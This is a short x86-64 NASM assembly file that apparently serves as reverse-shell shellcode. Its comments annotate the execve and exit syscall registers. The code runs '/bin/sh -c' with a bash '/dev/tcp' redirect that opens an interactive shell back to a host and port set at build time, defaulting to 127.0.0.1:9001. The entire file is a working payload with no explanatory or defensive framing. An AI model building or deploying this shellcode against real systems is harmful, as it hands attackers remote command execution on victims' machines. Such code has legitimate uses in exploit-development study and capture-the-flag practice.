BITS 64

; RAX=0x3B  execve(
; RDI=          const char *filename,
; RSI=          const char *const *argv,
; RDX=          const char *const *envp
; syscall   );

; RAX=0x3C  exit(
; RDI=          int error_code
; syscall   );

; set LHOST, LPORT on make

%ifndef LHOST
    %define LHOST "127.0.0.1"
%endif
%ifndef LPORT
    %define LPORT "9001"
%endif

section .text
    global _start

_start:
    xor rax, rax
    
    lea rdi, [rel argv1]    ; const char *filename      <= argv1
    
    push rax                ; Stack     <= NULL
    lea rcx, [rel argv3]    ; ---------------------┐
    push rcx                ; Stack     <= argv3 <-┘
    lea rcx, [rel argv2]    ; ---------------------┐
    push rcx                ; Stack     <= argv2 <-┘
    lea rcx, [rel argv1]    ; ---------------------┐
    push rcx                ; Stack     <= argv1 <-┘
    mov rsi, rsp            ; const char *const *argv   <= Stack

    mov rdx, rax            ; const char *const *envp   <= NULL
    mov rax, 0x3B           ; execve()
    syscall

    mov rdi, 0x0            ; int error_code            <= 0x0
    mov rax, 0x3C           ; exit()
    syscall

argv1   db "/bin/sh", 0
argv2   db "-c", 0
argv3   db "/bin/sh -i >& /dev/tcp/", LHOST,"/", LPORT," 0>&1", 0